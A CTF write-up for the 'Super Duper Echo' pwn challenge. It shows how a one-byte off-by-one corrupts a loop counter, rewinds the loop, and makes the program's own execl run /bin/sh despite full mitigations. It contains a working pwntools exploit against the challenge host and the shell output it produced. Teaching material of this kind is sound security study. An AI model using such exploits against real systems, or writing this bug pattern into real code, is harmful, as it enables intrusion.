# Super Duper Echo: beating every mitigation with a single loop counter

**Category:** pwn · **Points:** 492 · **Platform:** [polygl0ts Friday](https://friday.polygl0ts.ch/) · **Files:** `chal` (binary), `chal.c` (source)

---

## Summary

The binary ships with *every* modern mitigation switched on: Full RELRO, stack canary, NX, PIE, and even Intel CET (shadow stack + IBT). My first instinct was to close the tab. None of them matter. The bug is a one-byte off-by-one that doesn't touch a return address, a GOT entry, or a function pointer. Instead it overwrites a **loop counter**, rewinds the loop, and tricks the program's own `execl` into running `/bin/sh`. The final exploit contains zero addresses, so it doesn't even notice that ASLR exists.

---

## First look

Standard opening. Before reading a line of code I want to know the shape of the target:

```console
$ file chal
chal: ELF 64-bit LSB pie executable, x86-64, dynamically linked,
      interpreter /lib64/ld-linux-x86-64.so.2, ... not stripped

$ pwn checksec chal
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

That's the full set. Quick mental triage of what each one kills:

- **Full RELRO**: the GOT is mapped read-only after startup, so the classic "overwrite a GOT entry with `system`" is dead. (Confirmed in `readelf -d`: `FLAGS BIND_NOW` + a `GNU_RELRO` segment.)
- **Stack canary**: a linear overflow toward the saved return address trips `__stack_chk_fail`.
- **NX**: the stack is writable but not executable, so no shellcode-on-the-stack.
- **PIE**: the binary's own code and data are at a random base, so there are no fixed addresses to jump to without a leak.
- **CET (SHSTK + IBT)**: the CPU keeps a shadow copy of return addresses (ROP gets caught on `ret`) and forces every indirect-branch target to start with `endbr64` (JOP/COP gets caught).

Stare at that list and notice the pattern: **every single mitigation defends one thing, the integrity of control flow.** Smashed return addresses, injected shellcode, hijacked function pointers, gadget chains. So if there's a bug here, it cannot be a control-flow hijack. That realization is what turned "this is hopeless" into "this is interesting". It told me exactly where *not* to look.

## The source

It's short, which in pwn usually means the bug is conceptual rather than buried. Trimmed to the interesting parts:

```c
#define SZ 64
#define NB 4

struct {
    char   argv[NB][SZ];   // 4 buffers of 64 bytes
    size_t index;          // loop counter
    size_t cmd;
    size_t n;              // bytes read
} locals;

strcpy(locals.argv[0], "/bin/echo");
strcpy(locals.argv[1], "/bin/echo");

for (locals.index = 2; locals.index < NB; ++locals.index) {
    printf("arg %zu> ", locals.index - 1);
    locals.n = read(0, locals.argv[locals.index], SZ);
    locals.argv[locals.index][locals.n] = 0;       // <-- keep an eye on this
}

execl(locals.argv[1], locals.argv[1], locals.argv[2], locals.argv[3], NULL);
```

What do I control, and what don't I? The loop only ever touches `index = 2, 3`, so I own `argv[2]` and `argv[3]` outright. `argv[0]` and `argv[1]` are hardcoded to `/bin/echo` before the loop and, supposedly, never touched again. And the finish line is `execl`, which **runs whatever string is in `argv[1]` as a program.**

So the win condition writes itself: get something other than `/bin/echo` into `argv[1]`. `/bin/echo` with any arguments just prints them, so no shell and no flag. If `argv[1]` is truly out of reach, the challenge is impossible. It isn't.

## The bug: a one-byte overshoot

Look again at the two lines inside the loop:

```c
locals.n = read(0, locals.argv[locals.index], SZ);   // SZ == 64
locals.argv[locals.index][locals.n] = 0;             // write NUL at offset n
```

Each buffer is exactly 64 bytes (valid indices `0..63`). `read` can return up to `SZ == 64`. So if I send exactly 64 bytes, `n == 64`, and the NUL terminator is written to `argv[index][64]`, one byte **past** the end of the buffer. Textbook off-by-one (CWE-787).

The struct has no padding (`4 * 64 = 256` is 8-aligned), so the fields sit back-to-back. Here's the layout, offsets relative to the struct base (`rbp-0x120`, all verified against the disassembly):

```
        +-----------------------------------------------+
 +0x00  | argv[0]   64 bytes   "/bin/echo"              |
        +-----------------------------------------------+
 +0x40  | argv[1]   64 bytes   "/bin/echo"   <-- execl runs THIS
        +-----------------------------------------------+
 +0x80  | argv[2]   64 bytes   <- my input              |
        +-----------------------------------------------+
 +0xC0  | argv[3]   64 bytes   <- my input              |
        +-----------------------------------------------+
 +0x100 | index     8 bytes    loop counter   <-- argv[3][64] writes HERE
        +-----------------------------------------------+
 +0x108 | cmd       8 bytes                              |
        +-----------------------------------------------+
 +0x110 | n         8 bytes    last read count           |
        +-----------------------------------------------+
```

The overshoot from `argv[3]` is the one that matters. `argv[3]` starts at `+0xC0` (192), so `argv[3][64]` lands at `192 + 64 = 256 = +0x100`, which is byte 0 of `index`. The off-by-one doesn't smash a return address (canary and shadow stack never get involved). It corrupts the **loop counter**. That's the whole trick, and it's why none of the mitigations fire.

## The key insight: rewinding the loop

Here's the part that made me grin. Picture the moment the program prints `arg 2> `. That's `index - 1`, so internally `index == 3`. A `size_t` is 8 bytes, little-endian:

```
index = 3   ->   03 00 00 00 00 00 00 00
```

Now I send exactly 64 bytes into `argv[3]`. In order:

```
1) read() returns n = 64
2) argv[3][64] = 0    ->   writes 0 into byte 0 of index

index:   03 00 00 00 00 00 00 00      (3)
              |
              v  zero the low byte
index:   00 00 00 00 00 00 00 00      (0)

3) loop runs ++index   ->   index = 1
4) check  index < 4    ->   1 < 4 = TRUE, body runs again
```

`index` is now **1**. And the loop body with `index == 1` does:

```c
read(0, locals.argv[1], 64);   // writes into argv[1], the execl target
```

By zeroing one byte of the counter, I rewound the loop into reading the buffer that was supposed to be untouchable. The author "knew" the loop only covered indices 2 and 3, so `argv[1]` was safe. The loop counter disagreed.

```mermaid
flowchart LR
  A["index=2<br/>read argv[2]"] --> B["index=3<br/>read argv[3]"]
  B -->|"send 64B<br/>off-by-one"| C["index 3→0<br/>then ++ → 1"]
  C --> D["index=1<br/>read argv[1]"]
  D --> E["index=2<br/>read argv[2]"]
  E --> F["index=3<br/>read argv[3]<br/>(send &lt;64B → exit)"]
  F --> G["execl('/bin/sh','/bin/sh','-c','sh')"]
```

## Reaching a shell

After the rewind, the loop keeps running and I get fresh writes to `argv[1]`, then `argv[2]`, then `argv[3]`. So I get to set all three strings that feed:

```c
execl(argv[1], argv[1], argv[2], argv[3], NULL);
//      prog     argv0     argv1     argv2
```

The naive move is to point everything at a shell, but `execl("/bin/sh", "/bin/sh", "/bin/sh", "/bin/sh")` fails: a shell given a non-option argument treats it as a *script file* to run, so `/bin/sh` tries to execute the ELF binary `/bin/sh` as a script and dies. The fix is the `-c` flag, which means "the next argument is a command string, run it":

```
/bin/sh   -c   sh
 argv[1] argv[2] argv[3]
```

This gives `execl("/bin/sh", "/bin/sh", "-c", "sh", NULL)`, so the shell runs the command `sh` and spawns an interactive shell. (I used `sh` rather than `cat flag` because I didn't know the flag's filename yet, so it was better to land a shell and look around.)

Putting the byte budget together, the loop prompts five times (remember the printed number is `index - 1`):

| # | Prompt  | real `index` | I send            | Effect                                   |
|---|---------|--------------|-------------------|------------------------------------------|
| 1 | `arg 1>`| 2            | `A`               | advance; this buffer is rewritten later  |
| 2 | `arg 2>`| 3            | `A` × **64**      | off-by-one → `index` 3→0→1 (the rewind)   |
| 3 | `arg 0>`| 1            | `/bin/sh`         | overwrite `argv[1]` (the execl target)    |
| 4 | `arg 1>`| 2            | `-c`              | set `argv[2]`                             |
| 5 | `arg 2>`| 3            | `sh` (**< 64**)   | set `argv[3]`; no overflow → loop exits   |

## Two traps worth knowing

1. **Use `send`, not `sendline`.** The program null-terminates at exactly `n` bytes. A trailing `\n` from `sendline` makes `argv[1]` the string `"/bin/sh\n"`, a file that doesn't exist, and `execl` fails silently. Control the exact bytes.
2. **Step 2 needs *exactly* 64, step 5 needs *fewer*.** 64 makes `read` return 64 so the NUL lands on `index` (the rewind). The final write must be `< 64` so it *doesn't* overflow, letting `index` reach 4 and the loop exit into `execl`.

## Exploit

```python
from pwn import *

context.binary = elf = ELF('./chal')
# p = process('./chal')                      # local
p = remote('friday.polygl0ts.ch', 12002)     # remote

def send_arg(data):
    p.recvuntil(b'> ')               # sync on the "arg N> " prompt
    p.send(data)                     # send(), never sendline()

send_arg(b'A')                       # 1: advance past index=2
send_arg(b'A' * 64)                  # 2: off-by-one, index 3 -> 0 -> 1
send_arg(b'/bin/sh')                 # 3: overwrite argv[1]
send_arg(b'-c')                      # 4: argv[2]
send_arg(b'sh')                      # 5: argv[3], <64 so the loop exits -> execl

p.interactive()                      # ls; cat flag*
```

```console
$ python3 solve.py
[+] Opening connection to friday.polygl0ts.ch on port 12002: Done
[*] Switching to interactive mode
$ ls
chal
flag
run
$ cat flag
friday{1s_th4t_3ch0????}
```

**Flag:** `friday{1s_th4t_3ch0????}`

## Takeaway

The lesson isn't "I learned a lot." It's a concrete idea I'll carry into the next challenge: **mitigations are control-flow integrity tools.** Canary, shadow stack, NX, Full RELRO, and IBT all exist to stop an attacker from *redirecting execution*. This bug never redirects execution. Every instruction that runs is one the author wrote, in the order they wrote it. I only changed the *data* those instructions operate on, a single byte of a `size_t`, and let the program walk itself into a shell.

So when a `checksec` lights up green across the board, that's not a wall telling you to go home. It's a hint: the answer isn't in the control flow they spent all that effort protecting. It's in the logic they assumed was correct. An off-by-one on a loop counter (CWE-787 feeding CWE-697, an incorrect loop bound) is invisible to all of it.

Best part: re-read the exploit. Not one address. ASLR, PIE, and the random libc base are all irrelevant, because the attack lives entirely in the program's own variables. It would work the same on any machine, any libc, with the mitigations on or off. That's the kind of bug they can't patch with a compiler flag.
